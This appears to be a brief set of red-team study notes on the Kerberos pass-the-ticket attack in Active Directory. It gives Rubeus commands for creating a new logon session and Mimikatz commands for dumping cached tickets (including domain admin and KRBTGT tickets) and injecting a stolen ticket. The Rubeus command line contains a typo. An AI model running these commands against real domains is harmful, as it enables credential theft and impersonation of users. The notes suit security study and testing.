- Pass the ticket attack. 
- Impersonating users on an AD domain
- Adds kerebros tickets to a logon session
- A logon session can only hold 1 ticket at a time, so it's best to create a logon session to use for this. 
- Creating a new logon session requires you have obtained elevated privileges 

## Rubeus

- Create a new process 

`Rubeus.exe createnetonly /programC:\Windows\System32\cmd.exe` 

- Pass a TGT into the new LUID

## Mimikatz

- Use mimikatz to get all the kerberos tickets
  - Check to see if there are any kerberos tickets for the DA
  - Want KRBTGT tickets which might be cached. 


```
privilege::debug
sekurlsa::tickets /export

```

Have a look through the tickets 



To reuse a ticket:

```
privilege::debug
kerberos::ptt ticket.kirbi
```

